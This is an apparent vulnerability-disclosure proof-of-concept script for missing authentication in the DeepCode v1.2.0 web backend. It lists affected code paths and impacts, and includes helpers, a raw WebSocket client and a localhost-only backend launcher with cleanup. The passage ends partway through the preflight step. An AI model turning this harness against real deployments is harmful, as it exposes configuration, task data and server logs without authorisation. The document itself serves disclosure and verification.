#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 new_ui backend missing authentication (credential-free access to all REST / WebSocket endpoints)
==================================================================================
CWE-306: Missing Authentication for Critical Function

Affected product: DeepCode v1.2.0 (HKUDS/DeepCode)
Affected component (code paths):
    - new_ui/backend/main.py:77-106
        After the FastAPI app is created, only CORSMiddleware is registered
        (lines 85-91), followed directly by include_router calls mounting
        4 REST router groups (lines 94-101) and 3 WebSocket router groups
        (lines 104-106); no authentication middleware, no router/handler-level
        Depends, and no API key/token/session validation of any kind.
    - new_ui/backend/settings.py:25-26
        Default host = "0.0.0.0" and port = 8000 make the unauthenticated
        backend reachable on all network interfaces by default.
    - deepcode.py:218,227,239-241
        The launcher explicitly starts the backend with
        uvicorn --host 0.0.0.0 --port 8000 on both the Windows path (line 227)
        and the Unix path (lines 239-241), so the default deployment is open
        on every network interface.
    - new_ui/backend/api/websockets/logs_ws.py:17-33
        The WebSocket /ws/logs/{session_id} endpoint calls
        await websocket.accept() unconditionally at line 33, with no
        authentication or origin validation; the session_id argument is never
        used inside the handler, so any value yields the same stream of the
        newest *.jsonl log file (lines 43-48 pick the file by mtime).
    - new_ui/backend/api/routes/workflows.py:185-203
        GET /api/v1/workflows/active returns task_id/status/progress/message/
        started_at of all running tasks without authentication; /recent also
        returns result/error, so UUID task ids can be enumerated.
    - new_ui/backend/services/workflow_service.py:71-73,370-377,386-388
        get_task is only a dict lookup with no ownership check; cancel_task
        sets any task_id to cancelled directly; get_active_tasks returns all
        running tasks.

Vulnerability summary:
  DeepCode's Web UI backend (new_ui/backend) is a FastAPI application that
  registers only the CORS middleware before mounting all business routes.
  The application contains no authentication/authorization control at all:
  no Depends/Security/HTTPBearer/APIKeyHeader, no session validation, and no
  localhost-only middleware. Any network client that can reach port 8000 may
  call 18 REST endpoints (configuration read, task enumeration, task
  cancellation, file upload/download/delete, LLM provider switching, ...) and
  connect to 3 WebSocket endpoints without credentials — among them
  /ws/logs/{session_id}, which continuously streams the server's newest log
  file (internal paths, stack traces, workflow details).
  Default host=0.0.0.0 (settings.py:25-26) and the launcher's --host 0.0.0.0
  (deepcode.py:227/239-241) make this surface reachable on all interfaces in
  a default deployment.

Trigger conditions:
  1. The backend service is running (uvicorn main:app --host 0.0.0.0 --port
     8000). If nothing listens on 127.0.0.1:8000, this PoC automatically
     starts an instance bound to 127.0.0.1 only from the deployment runtime
     directory for verification.
  2. The attacker can reach the target port (127.0.0.1:8000 by default here).
  3. No credentials, accounts, or sessions are required; no LLM call and no
     Docker are needed.

Impact:
  - Confidentiality: unauthenticated read of LLM configuration and model
    names, a provider-availability side channel, task lists/results/errors,
    and real-time server logs (internal paths, stack traces, workflow
    details).
  - Integrity: arbitrary task_id can be cancelled; the LLM provider can be
    switched; uploaded files can be deleted.
  - Availability: workflows can be submitted/cancelled to consume resources.
  - The default 0.0.0.0 binding makes all of the above reachable on the LAN
    or internet in a default deployment.

Verification logic (dynamic exploitation; for an HTTP zero-auth type no file
marker is used — the dynamic evidence is unauthenticated HTTP responses and
WebSocket handshakes/real log streams):
  [PREREQ]  Dynamically discover the source/runtime directories; dynamically
            import __init__.py to read version = 1.2.0; probe or auto-start
            the backend; confirm the target is the DeepCode New UI API.
  [STEP 1]  Baseline: (a) unknown task_id returns a business 404 (not
            401/403, proving there is no authentication gate);
            (b) credential-free requests and requests carrying invalid
            Authorization/Cookie headers return exactly the same 200 data
            (authentication headers are completely ignored).
  [STEP 2]  Credential-free read of the real configuration: /config/settings
            and /config/llm-providers return values consistent with the
            provider/models in the on-disk mcp_agent.config.yaml (proving
            the responses are real server configuration, not scripted).
  [STEP 3]  Credential-free enumeration of tasks and file endpoints:
            /workflows/active and /workflows/recent return task data
            structures; /files/info returns a business 404 rather than
            401/403.
  [STEP 4]  Credential-free retrieval of the full API surface: /openapi.json
            exposes 18 business REST routes, including cancel/delete/upload/
            llm-provider sensitive operations.
  [STEP 5]  WebSocket zero authentication: /ws/logs/poc_session completes the
            handshake and receives real server logs (content matches the
            newest *.jsonl on disk); any other session_id still receives the
            same log stream; /ws/workflow/* and /ws/code-stream/* also
            complete the handshake and unconditionally accept before deciding
            the task does not exist.
  [STEP 6]  Rollback: close all WebSocket connections; terminate the
            self-started process (if any) and confirm the port is closed;
            delete the temporary directory and log fixture to restore the
            environment to its pre-test state.

Test environment:
  - DeepCode v1.2.0 (deployed runtime), FastAPI + uvicorn backend
  - Python 3.9+ (standard library only, no third-party dependencies)
  - Interpreter: if the current interpreter can import the backend entry
    module main it is used directly; otherwise the deployment venv's python
    is discovered by relative path (no machine-specific absolute paths
    hardcoded)

Usage:
  python PoC.py
  python PoC.py --base-url http://127.0.0.1:8000
  DEEPCODE_POC_URL=http://127.0.0.1:8000 python PoC.py
  DEEPCODE_POC_FORCE_START=1 python PoC.py    # force a self-started instance to verify self-containment and cleanup
"""

import base64
import hashlib
import json
import os
import re
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request
import uuid
import warnings
from pathlib import Path
from urllib.parse import urlsplit

warnings.filterwarnings("ignore")  # silence harmless pydantic_settings warnings

# Defense: if the current directory contains same-named modules (e.g.
# settings.py / json.py) they could shadow standard library or target modules.
# This script depends only on the standard library; popping the script
# directory/current directory off sys.path does not affect its own imports.
try:
    if sys.path and (
        sys.path[0] == ""
        or os.path.abspath(sys.path[0]) == os.path.abspath(os.getcwd())
    ):
        sys.path.pop(0)
except Exception:
    pass

NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0) if os.name == "nt" else 0

# ============ ANSI colors (consistent with the original PoC) ============
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0


def check(name, condition, detail=""):
    """Record a single check result, printed as colored [PASS] / [FAIL]."""
    global PASSED, FAILED
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def section(title):
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def banner():
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 74 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0")
    print("  new_ui backend missing authentication (CWE-306)")
    print("  (dynamic exploitation PoC: credential-free REST + WebSocket access)" + C["reset"])
    print(C["cyan"] + "=" * 74 + C["reset"])
    print()


# ============================================================
# Common utilities
# ============================================================


def display_path(path, root=None):
    """Display a path as a neutral relative form to avoid exposing machine-specific absolute paths in output."""
    if path is None:
        return "<not found>"
    try:
        p = Path(path).resolve()
        if root:
            try:
                return str(p.relative_to(Path(root).resolve()))
            except Exception:
                pass
        parts = p.parts
        if len(parts) >= 3:
            return str(Path(*parts[-3:]))
        return str(p)
    except Exception:
        return str(path)


def decode_json(text):
    """Parse response text as JSON; return None on failure."""
    try:
        return json.loads(text)
    except Exception:
        return None


def http_get(base_url, path, headers=None, timeout=15):
    """Send a GET request, return (status, body_text); on connection failure return (0, error text)."""
    url = base_url.rstrip("/") + path
    req = urllib.request.Request(url, method="GET")
    if headers:
        for key, value in headers.items():
            req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        try:
            body = exc.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return exc.code, body
    except Exception as exc:
        return 0, "%s: %s" % (type(exc).__name__, exc)


def http_json(base_url, path, headers=None, timeout=15):
    """Send a GET and parse JSON, return (status, obj_or_None)."""
    status, body = http_get(base_url, path, headers=headers, timeout=timeout)
    return status, decode_json(body)


def tcp_open(host, port, timeout=1.5):
    """Whether a TCP port has a listener (a successful connect counts as open)."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)
    try:
        return sock.connect_ex((host, int(port))) == 0
    except Exception:
        return False
    finally:
        try:
            sock.close()
        except Exception:
            pass


def pick_free_port(preferred):
    """Return the preferred port when free; otherwise let the OS assign a free port.

    Note: Windows allows binding 127.0.0.1:port even when 0.0.0.0:port is
    already listening, so we must also check whether the port already has a
    listener to avoid sharing a port with an existing instance.
    """
    for candidate in (preferred, 0):
        if candidate and tcp_open("127.0.0.1", int(candidate), timeout=0.5):
            continue
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.bind(("127.0.0.1", int(candidate)))
            return sock.getsockname()[1]
        except OSError:
            continue
        finally:
            try:
                sock.close()
            except Exception:
                pass
    return 0


def split_base(base_url):
    """Split base_url -> (host, port, use_tls)."""
    parts = urlsplit(base_url)
    host = parts.hostname or "127.0.0.1"
    port = parts.port or (443 if parts.scheme == "https" else 80)
    return host, port, parts.scheme == "https"


def parse_base_url_arg():
    """Parse --base-url / DEEPCODE_POC_URL."""
    base = os.environ.get("DEEPCODE_POC_URL", "").strip()
    argv = sys.argv[1:]
    index = 0
    while index < len(argv):
        if argv[index] in ("--base-url", "--url") and index + 1 < len(argv):
            base = argv[index + 1].strip()
            index += 2
        elif argv[index] in ("-h", "--help"):
            print("Usage: python PoC.py [--base-url http://127.0.0.1:8000]")
            sys.exit(0)
        else:
            index += 1
    return base.rstrip("/") if base else None


def probe_deepcode(base_url, timeout=3):
    """Confirm the target really is the DeepCode New UI API via the OpenAPI title."""
    status, data = http_json(base_url, "/openapi.json", timeout=timeout)
    if status != 200 or not isinstance(data, dict):
        return False
    info = data.get("info") or {}
    return info.get("title") == "DeepCode New UI API"


def wait_health(base_url, timeout):
    """Wait for /health to return 200."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, _ = http_get(base_url, "/health", timeout=2)
        if status == 200:
            return True
        time.sleep(0.5)
    return False


# ============================================================
# Target discovery (source / runtime / deployment venv)
# ============================================================


def discover_layout():
    """Discover the DeepCode project directories upward from this script's location.

    Returns a dict:
      workspace_root: workspace root containing targets/projects/DeepCode-1.2.0
      project_root:   DeepCode project root (contains __init__.py / mcp_agent.config.yaml)
      backend_dir:    new_ui/backend (contains main.py)
      deploy_root:    deployment directory (contains .venv)
    """
    here = Path(__file__).resolve()
    candidates = []

    def add_backend(path):
        path = Path(path)
        if (path / "main.py").is_file():
            candidates.append(path)

    env_backend = os.environ.get("DEEPCODE_BACKEND_DIR")
    if env_backend:
        add_backend(env_backend)

    env_runtime = os.environ.get("DEEPCODE_RUNTIME_DIR")
    if env_runtime:
        add_backend(Path(env_runtime) / "new_ui" / "backend")

    for ancestor in here.parents:
        marker = ancestor / "targets" / "projects" / "DeepCode-1.2.0"
        if not marker.is_dir():
            continue
        add_backend(marker / "deploy" / "runtime" / "DeepCode-1.2.0" / "new_ui" / "backend")
        add_backend(marker / "DeepCode-1.2.0" / "new_ui" / "backend")

    unique = []
    seen = set()
    for candidate in candidates:
        key = os.path.normcase(str(candidate.resolve()))
        if key not in seen:
            seen.add(key)
            unique.append(candidate.resolve())

    layout = {
        "workspace_root": None,
        "project_root": None,
        "backend_dir": None,
        "deploy_root": None,
    }
    if not unique:
        return layout

    backend_dir = unique[0]
    layout["backend_dir"] = backend_dir
    layout["project_root"] = backend_dir.parent.parent  # new_ui/backend -> new_ui -> project

    for ancestor in [backend_dir] + list(backend_dir.parents):
        if ancestor.name == "deploy" and (ancestor / ".venv").exists():
            layout["deploy_root"] = ancestor
            break
        if (ancestor / "deploy" / ".venv").exists():
            layout["deploy_root"] = ancestor / "deploy"
            break
        if (ancestor / ".venv").exists() and (ancestor / "runtime").exists():
            layout["deploy_root"] = ancestor
            break

    for ancestor in [backend_dir] + list(backend_dir.parents):
        if (ancestor / "targets" / "projects" / "DeepCode-1.2.0").is_dir():
            layout["workspace_root"] = ancestor
            break

    return layout


def can_import_server_deps(python_path):
    """Check whether an interpreter can import uvicorn + fastapi (fallback when the backend directory is unknown)."""
    try:
        proc = subprocess.run(
            [python_path, "-c", "import uvicorn, fastapi"],
            capture_output=True,
            timeout=40,
            creationflags=NO_WINDOW,
        )
        return proc.returncode == 0
    except Exception:
        return False


def can_run_backend(python_path, backend_dir):
    """Check whether an interpreter can really import the backend app entry (only counts if dependencies are usable)."""
    if not backend_dir:
        return can_import_server_deps(python_path)
    try:
        proc = subprocess.run(
            [python_path, "-c", "import main"],
            cwd=str(backend_dir),
            capture_output=True,
            timeout=90,
            creationflags=NO_WINDOW,
        )
        return proc.returncode == 0
    except Exception:
        return False


def find_server_python(layout):
    """Choose the interpreter used to run the backend subprocess.

    Prefer sys.executable (current environment; if it can already import the
    backend dependencies it is the deployment environment); otherwise locate
    the venv interpreter from the discovered deployment directory (relative
    path discovery, nothing hardcoded).
    """
    candidates = []
    if sys.executable:
        candidates.append(sys.executable)

    deploy_root = layout.get("deploy_root")
    if deploy_root:
        candidates.append(str(Path(deploy_root) / ".venv" / "Scripts" / "python.exe"))
        candidates.append(str(Path(deploy_root) / ".venv" / "bin" / "python"))

    backend_dir = layout.get("backend_dir")
    if backend_dir:
        for ancestor in [backend_dir] + list(backend_dir.parents)[:4]:
            candidates.append(str(ancestor / ".venv" / "Scripts" / "python.exe"))
            candidates.append(str(ancestor / ".venv" / "bin" / "python"))

    seen = set()
    for candidate in candidates:
        if not candidate:
            continue
        key = os.path.normcase(os.path.abspath(candidate))
        if key in seen:
            continue
        seen.add(key)
        if os.path.isfile(candidate) and can_run_backend(candidate, backend_dir):
            return candidate
    return None


def version_from_ast(init_path):
    """Fallback: read the __version__ assignment from the package __init__.py via the AST."""
    try:
        import ast

        tree = ast.parse(Path(init_path).read_text(encoding="utf-8", errors="replace"))
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for target in node.targets:
                    if isinstance(target, ast.Name) and target.id == "__version__":
                        value = ast.literal_eval(node.value)
                        if isinstance(value, str):
                            return value
    except Exception:
        return None
    return None


def read_deepcode_version(server_python, project_root):
    """Dynamically import the target package __init__.py and read __version__."""
    code = (
        "import importlib.util, sys\n"
        "sys.path.insert(0, '.')\n"
        "spec = importlib.util.spec_from_file_location('deepcode_pkg_meta', '__init__.py')\n"
        "mod = importlib.util.module_from_spec(spec)\n"
        "spec.loader.exec_module(mod)\n"
        "print(mod.__version__)\n"
    )
    try:
        proc = subprocess.run(
            [server_python, "-c", code],
            cwd=str(project_root),
            capture_output=True,
            text=True,
            timeout=90,
            creationflags=NO_WINDOW,
        )
        if proc.returncode == 0 and proc.stdout.strip():
            lines = proc.stdout.strip().splitlines()
            return lines[-1].strip(), "dynamic import of __init__.py"
        stderr = (proc.stderr or "").strip()
        if stderr:
            return None, stderr.splitlines()[-1][:160]
        return None, "exit=%s" % proc.returncode
    except Exception as exc:
        return None, "%s: %s" % (type(exc).__name__, exc)


def parse_model_config(config_path):
    """Minimal YAML reader: only the top-level llm_provider and each provider's three model keys."""
    path = Path(config_path)
    if not path.exists():
        return None
    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except Exception:
        return None

    def strip_quotes(value):
        value = (value or "").strip()
        if len(value) >= 2 and value[0] == value[-1] and value[0] in ("'", '"'):
            return value[1:-1]
        return value

    provider = None
    sections = {}
    current = None
    for raw in text.splitlines():
        line = raw.split("#", 1)[0].rstrip()
        if not line.strip():
            continue
        if not raw.startswith((" ", "\t")):
            match = re.match(r"^([A-Za-z0-9_\-]+):\s*(.*)$", line)
            if not match:
                continue
            key, value = match.group(1), match.group(2).strip()
            if key == "llm_provider":
                provider = strip_quotes(value)
            current = key if value == "" else None
        elif current:
            match = re.match(
                r"^\s+(default_model|planning_model|implementation_model):\s*(.*)$",
                line,
            )
            if match:
                sections.setdefault(current, {})[match.group(1)] = strip_quotes(
                    match.group(2)
                )

    if not provider or provider not in sections:
        return None
    models = sections[provider]
    return {
        "provider": provider,
        "models": {
            "default": models.get("default_model", ""),
            "planning": models.get("planning_model", ""),
            "implementation": models.get("implementation_model", ""),
        },
    }


def read_log_entries(logs_dir, max_files=3, max_lines=40):
    """Read log entries from the newest *.jsonl files on disk (for WS evidence comparison)."""
    entries = []
    if not logs_dir:
        return entries
    try:
        files = sorted(
            Path(logs_dir).glob("*.jsonl"),
            key=lambda p: p.stat().st_mtime,
            reverse=True,
        )
    except Exception:
        return entries
    for log_file in files[:max_files]:
        try:
            lines = log_file.read_text(encoding="utf-8", errors="replace").splitlines()
        except Exception:
            continue
        for line in lines[:max_lines]:
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
            except Exception:
                entries.append({"message": line, "level": "INFO", "namespace": ""})
                continue
            entries.append(
                {
                    "message": obj.get("message", ""),
                    "level": obj.get("level", "INFO"),
                    "namespace": obj.get("namespace", ""),
                }
            )
    return entries


def ensure_log_fixture(project_root, state):
    """Create a neutral log fixture if the target logs directory has no *.jsonl yet.

    logs_ws.py stays silent when there are no log files; the fixture lets a
    fresh deployment still dynamically prove "the server log stream is
    readable without credentials". It is deleted when the test ends.
    """
    if not project_root:
        return None
    logs_dir = Path(project_root) / "logs"
    try:
        if list(logs_dir.glob("*.jsonl")):
            return None
    except Exception:
        pass

    created_dir = None
    try:
        if not logs_dir.exists():
            logs_dir.mkdir(parents=True, exist_ok=True)
            created_dir = str(logs_dir)
        fixture = logs_dir / "poc_session.jsonl"
        lines = [
            json.dumps(
                {
                    "level": "INFO",
                    "timestamp": "2026-01-01T00:00:0%d" % index,
                    "namespace": "poc.verify",
                    "message": "poc log line %d" % index,
                },
                ensure_ascii=False,
            )
            for index in range(1, 4)
        ]
        fixture.write_text("\n".join(lines) + "\n", encoding="utf-8")
        state["fixture_logs_created"] = created_dir
        return str(fixture)
    except Exception:
        return None


# ============================================================
# Minimal RFC6455 WebSocket client (standard library only)
# ============================================================


class WSClient:
    """Minimal WebSocket client: handshake validation + text frame reads + close frame."""

    GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

    def __init__(self, host, port, path, timeout=10, use_tls=False):
        self.host = host
        self.port = int(port)
        self.path = path
        self.buf = b""
        self.status_line = ""
        self.headers = {}
        self.accepted = False
        self.accept_ok = False
        raw = socket.create_connection((host, self.port), timeout=timeout)
        if use_tls:
            raw = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
        self.sock = raw
        self.sock.settimeout(timeout)

    def handshake(self):
        key = base64.b64encode(os.urandom(16)).decode()
        request = (
            "GET %s HTTP/1.1\r\n"
            "Host: %s:%d\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            "Sec-WebSocket-Key: %s\r\n"
            "Sec-WebSocket-Version: 13\r\n"
            "User-Agent: poc-client\r\n\r\n"
        ) % (self.path, self.host, self.port, key)
        self.sock.sendall(request.encode())

        data = b""
        while b"\r\n\r\n" not in data:
            chunk = self.sock.recv(4096)
            if not chunk:
                break
            data += chunk
            if len(data) > 65536:
                break
        head, _, rest = data.partition(b"\r\n\r\n")
        self.buf = rest
        lines = head.decode("latin-1", "replace").split("\r\n")
        self.status_line = lines[0] if lines else ""
        for line in lines[1:]:
            if ":" in line:
                name, value = line.split(":", 1)
                self.headers[name.strip().lower()] = value.strip()

        self.accepted = self.status_line.startswith("HTTP/1.1 101")
        expected = base64.b64encode(
            hashlib.sha1((key + self.GUID).encode()).digest()
        ).decode()
        self.accept_ok = self.headers.get("sec-websocket-accept") == expected
        return self.accepted and self.accept_ok

    def _recv_exact(self, count):
        while len(self.buf) < count:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise ConnectionError("closed")
            self.buf += chunk
        out, self.buf = self.buf[:count], self.buf[count:]
        return out

    def _read_frame(self):
        header = self._recv_exact(2)
        first, second = header[0], header[1]
        fin = bool(first & 0x80)
        opcode = first & 0x0F
        masked = bool(second & 0x80)
        length = second & 0x7F
        if length == 126:
            length = struct.unpack(">H", self._recv_exact(2))[0]
        elif length == 127:
            length = struct.unpack(">Q", self._recv_exact(8))[0]
        mask = self._recv_exact(4) if masked else None
        payload = self._recv_exact(length)
        if masked and mask:
            payload = bytes(
                payload[index] ^ mask[index % 4] for index in range(len(payload))
            )
        return fin, opcode, payload

    def _send_frame(self, opcode, payload=b""):
        header = bytearray([0x80 | opcode])
        length = len(payload)
        if length < 126:
            header.append(0x80 | length)
        elif length < 65536:
            header.append(0x80 | 126)
            header += struct.pack(">H", length)
        else:
            header.append(0x80 | 127)
            header += struct.pack(">Q", length)
        mask = os.urandom(4)
        header += mask
        masked = bytes(payload[index] ^ mask[index % 4] for index in range(length))
        self.sock.sendall(bytes(header) + masked)

    def recv_message(self, timeout=8):
        """Return (kind, payload). kind is one of text/binary/close/closed/timeout."""
        self.sock.settimeout(timeout)
        try:
            while True:
                fin, opcode, payload = self._read_frame()
                if opcode == 0x9:  # ping -> pong
                    self._send_frame(0xA, payload)
                    continue
                if opcode == 0xA:  # pong
                    continue
                if opcode == 0x8:  # close
                    return "close", None
                if opcode in (0x1, 0x2):
                    data = payload
                    while not fin:
                        fin2, opcode2, payload2 = self._read_frame()
                        if opcode2 == 0x0:
                            data += payload2
                            fin = fin2
                    if opcode == 0x1:
                        return "text", data.decode("utf-8", "replace")
                    return "binary", data
        except socket.timeout:
            return "timeout", None
        except ConnectionError:
            return "closed", None

    def close(self):
        try:
            self._send_frame(0x8, struct.pack(">H", 1000))
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


def make_ws(state, host, port, path, use_tls=False, timeout=10):
    """Create and register a WS client (for unified cleanup)."""
    client = WSClient(host, port, path, timeout=timeout, use_tls=use_tls)
    state["ws_clients"].append(client)
    return client


def safe_handshake(client):
    try:
        return client.handshake()
    except Exception:
        return False


def collect_ws_json(client, max_messages, timeout):
    """Read several WS text messages and parse them into a JSON list."""
    messages = []
    while len(messages) < max_messages:
        kind, payload = client.recv_message(timeout=timeout)
        if kind != "text":
            break
        obj = decode_json(payload)
        if isinstance(obj, dict):
            messages.append(obj)
    return messages


def collect_first_json(client, timeout):
    messages = collect_ws_json(client, 1, timeout)
    return messages[0] if messages else None


def match_log_entries(messages, logs_dir):
    """Compare WS-received log messages against the newest *.jsonl entries on disk (evidence authenticity)."""
    entries = read_log_entries(logs_dir)
    if not entries:
        return False, "no comparable *.jsonl log found on disk"
    for message in messages:
        if not isinstance(message, dict) or message.get("type") != "log":
            continue
        for entry in entries:
            if (
                message.get("message") == entry.get("message")
                and message.get("level", "INFO") == entry.get("level", "INFO")
                and message.get("namespace", "") == entry.get("namespace", "")
            ):
                text = str(message.get("message", ""))[:60]
                return True, "matched log: %r" % text
    first = ""
    if messages:
        first = str(messages[0].get("message", ""))[:60]
    return False, "no match; first=%r" % first


# ============================================================
# Backend process start / stop
# ============================================================


def start_backend(state, server_python, preferred_port):
    """Start uvicorn as a subprocess (bound to 127.0.0.1 only), return (ok, detail)."""
    backend_dir = state["layout"]["backend_dir"]
    project_root = state.get("project_root")
    port = pick_free_port(preferred_port)
    port_preexisting_open = bool(port) and tcp_open(
        "127.0.0.1", port, timeout=0.5
    )
    log_path = os.path.join(state["temp_dir"], "server.log")

    try:
        log_handle = open(log_path, "w", encoding="utf-8", errors="replace")
    except Exception as exc:
        return False, "cannot create server log: %s" % exc

    env = os.environ.copy()
    env["PYTHONUNBUFFERED"] = "1"
    env["PYTHONIOENCODING"] = "utf-8"

    command = [
        server_python,
        "-m",
        "uvicorn",
        "main:app",
        "--host",
        "127.0.0.1",
        "--port",
        str(port),
    ]
    try:
        proc = subprocess.Popen(
            command,
            cwd=str(backend_dir),
            stdout=log_handle,
            stderr=subprocess.STDOUT,
            env=env,
            creationflags=NO_WINDOW,
        )
    except Exception as exc:
        try:
            log_handle.close()
        except Exception:
            pass
        return False, "start failed: %s" % exc

    uploads_dir = Path(project_root) / "uploads" if project_root else None
    state.update(
        {
            "server_proc": proc,
            "server_log_fh": log_handle,
            "server_log_path": log_path,
            "started_port": port,
            "port_preexisting_open": port_preexisting_open,
            "started_by_us": True,
            "external": False,
            "base_url": "http://127.0.0.1:%d" % port,
            "uploads_dir": str(uploads_dir) if uploads_dir else None,
            "uploads_preexisting": uploads_dir.exists() if uploads_dir else True,
        }
    )

    deadline = time.time() + 60
    while time.time() < deadline:
        if proc.poll() is not None:
            break
        status, _ = http_get(state["base_url"], "/health", timeout=2)
        if status == 200:
            return True, "self-started instance 127.0.0.1:%d" % port
        time.sleep(0.5)

    try:
        log_handle.flush()
        tail = Path(log_path).read_text(encoding="utf-8", errors="replace")[-600:]
        tail = tail.replace("\n", " | ")
    except Exception:
        tail = ""
    return False, "start not ready (pid=%s) %s" % (proc.pid, tail)


def parse_server_pid(log_path):
    """Extract the real server process PID from the uvicorn log (the venv launcher may have a child process)."""
    try:
        text = Path(log_path).read_text(encoding="utf-8", errors="replace")
        match = re.search(r"Started server process \[(\d+)\]", text)
        if match:
            return int(match.group(1))
    except Exception:
        pass
    return None


def force_kill_pid(pid):
    """Best-effort force kill of a given PID."""
    try:
        if os.name == "nt":
            subprocess.run(
                ["taskkill", "/F", "/PID", str(pid)],
                capture_output=True,
                timeout=15,
                creationflags=NO_WINDOW,
            )
        else:
            os.kill(pid, 15)
        return True
    except Exception:
        return False


def pid_alive(pid):
    """Whether a PID is still alive (OpenProcess on Windows, signal 0 on POSIX)."""
    if not pid:
        return False
    try:
        if os.name == "nt":
            import ctypes

            process_query_limited_information = 0x1000
            handle = ctypes.windll.kernel32.OpenProcess(
                process_query_limited_information, False, int(pid)
            )
            if not handle:
                return False
            exit_code = ctypes.c_ulong()
            ok = ctypes.windll.kernel32.GetExitCodeProcess(
                handle, ctypes.byref(exit_code)
            )
            ctypes.windll.kernel32.CloseHandle(handle)
            return bool(ok) and exit_code.value == 259  # STILL_ACTIVE
        os.kill(int(pid), 0)
        return True
    except Exception:
        return False


def cleanup(state):
    """Clean up all test artifacts; return cleanup info for the STEP 6 assertions."""
    info = {}

    # 1) Close all WebSocket connections
    for client in state.get("ws_clients", []):
        try:
            client.close()
        except Exception:
            pass

    def _socket_closed(client):
        sock = getattr(client, "sock", None)
        if sock is None:
            return True
        try:
            return sock.fileno() == -1
        except Exception:
            return True

    info["ws_closed"] = all(
        _socket_closed(client) for client in state.get("ws_clients", [])
    )

    # 2) Stop the self-started server (external instances are untouched)
    proc = state.get("server_proc")
    if proc is not None:
        try:
            proc.terminate()
        except Exception:
            pass
        try:
            proc.wait(timeout=10)
        except Exception:
            try:
                proc.kill()
                proc.wait(timeout=5)
            except Exception:
                pass

        log_handle = state.get("server_log_fh")
        if log_handle:
            try:
                log_handle.flush()
            except Exception:
                pass
            try:
                log_handle.close()
            except Exception:
                pass

        port = state.get("started_port")
        port_preexisting_open = bool(state.get("port_preexisting_open"))
        server_pid = parse_server_pid(state.get("server_log_path"))

        def port_in_use():
            return bool(port) and not port_preexisting_open and tcp_open(
                "127.0.0.1", port, timeout=0.5
            )

        # The venv launcher may have a child process; first wait for a natural
        # exit (the port is observed to be released in about 1-2 seconds),
        # then force-kill by the real server PID parsed from the log.
        deadline = time.time() + 10
        while time.time() < deadline and port_in_use():
            time.sleep(0.5)
        if port_in_use() and server_pid:
            force_kill_pid(server_pid)
            deadline = time.time() + 8
            while time.time() < deadline and (
                port_in_use() or pid_alive(server_pid)
            ):
                time.sleep(0.5)

        alive = pid_alive(server_pid) if server_pid else (proc.poll() is None)
        stopped = (not alive) and (not port_in_use())
        info["server_state_ok"] = bool(stopped)
        if stopped:
            info["server_detail"] = (
                "self-started instance stopped (PID %d exited)" % server_pid
                if server_pid
                else "self-started instance stopped, port closed"
            )
        else:
            info["server_detail"] = "self-started instance still running (PID %s)" % server_pid
    else:
        base = state.get("base_url")
        healthy = bool(base) and probe_deepcode(base, timeout=3)
        info["server_state_ok"] = healthy
        info["server_detail"] = (
            "external instance unaffected (still reachable)" if healthy else "external instance unreachable"
        )

    # 3) Delete the log fixture (if created by this script)
    fixture_ok = True
    fixture = state.get("fixture")
    if fixture:
        try:
            Path(fixture).unlink()
        except FileNotFoundError:
            pass
        except Exception:
            fixture_ok = False
    created_dir = state.get("fixture_logs_created")
    if created_dir:
        try:
            Path(created_dir).rmdir()
        except Exception:
            pass

    # 4) If this run created an empty uploads directory, remove it
    uploads_ok = True
    if state.get("started_by_us") and state.get("uploads_dir"):
        uploads = Path(state["uploads_dir"])
        if not state.get("uploads_preexisting"):
            try:
                if uploads.exists() and not any(uploads.iterdir()):
                    uploads.rmdir()
            except Exception:
                uploads_ok = False

    # 5) Delete the temporary directory
    temp_dir = state.get("temp_dir")
    temp_ok = True
    if temp_dir:
        shutil.rmtree(temp_dir, ignore_errors=True)
        temp_ok = not Path(temp_dir).exists()

    info["artifacts_ok"] = fixture_ok and uploads_ok and temp_ok
    details = []
    details.append("fixture deleted" if fixture else "no fixture")
    details.append("temp dir deleted" if temp_ok else "temp dir left behind")
    details.append("uploads restored" if uploads_ok else "uploads left behind")
    info["artifacts_detail"] = "; ".join(details)
    return info


# ============================================================
# Verification steps
# ============================================================


def run_preflight(state):
    section("[PREREQ] Discover target, version, and service state dynamically")

    layout = discover_layout()
    state["layout"] = layout
    state["project_root"] = layout.get("project_root")

    check(
        "Dynamically discovered DeepCode source/runtime directory",
        bool(layout.get("backend_dir")),
        display_path(layout.get("backend_dir"), layout.get("workspace_root"))
        if layout.get("backend_dir")
        else "targets/projects/DeepCode-1.2.0 not found",
    )

    server_python = find_server_python(layout)
    state["server_python"] = server_python
    check(
        "Located a Python interpreter able to run the backend",
        bool(server_python),
        "found an interpreter that can import the backend entry main" if server_python else "not found",
    )

    version = None
    version_source = ""
    if server_python and state["project_root"]:
        version, version_source = read_deepcode_version(
            server_python, state["project_root"]
        )
    if not version and state["project_root"]:
        fallback = version_from_ast(Path(state["project_root"]) / "__init__.py")
        if fallback:
            version = fallback
